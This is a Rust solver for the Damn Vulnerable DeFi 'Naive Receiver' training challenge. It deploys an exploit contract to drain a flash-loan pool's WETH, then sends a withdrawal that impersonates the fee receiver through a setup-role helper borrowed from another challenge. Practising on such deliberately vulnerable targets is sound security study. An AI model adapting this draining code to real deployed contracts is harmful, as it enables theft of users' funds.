//! Damn Vulnerable DeFi — Naive Receiver.
//!
//! Empty the pool and the receiver into the recovery account.

use alloy::sol_types::SolCall;
use ctf::Actor;
use ctf::ethereum::damn_vulnerable_defi::naive_receiver::*;

alloy::sol!(
    #[sol(rpc)]
    DvdExploits,
    "out/DvdExploits.sol/DvdExploits.json"
);

pub struct Exploit;

#[async_trait::async_trait]
impl ctf::Exploit for Exploit {
    type Target = Target;

    async fn attack(
        self,
        target: &Target,
        offender: &Actor,
    ) -> eyre::Result<()> {
        let provider = offender.provider();
        let pool = NaiveReceiverPool::new(target.address, provider.clone());
        let weth = pool.weth().call().await?;
        let fee_receiver = pool.feeReceiver().call().await?;

        let setup = crate::clanker::roles()?;
        DvdExploits::deploy(setup.provider().clone())
            .await?
            .naiveReceiver(target.address, weth, target.receiver)
            .from(offender.address())
            .send()
            .await?
            .watch()
            .await?;
        let balance = WETH::new(weth, provider.clone())
            .balanceOf(target.address)
            .call()
            .await?;
        let setup = crate::clanker::roles()?;
        ctf::ethereum::damn_vulnerable_defi::the_rewarder::send_as(
            &setup,
            fee_receiver,
            target.address,
            NaiveReceiverPool::withdrawCall {
                amount: balance,
                receiver: target.recovery,
            }
            .abi_encode(),
            "the fee collector withdrawal",
        )
        .await?;
        Ok(())
    }
}
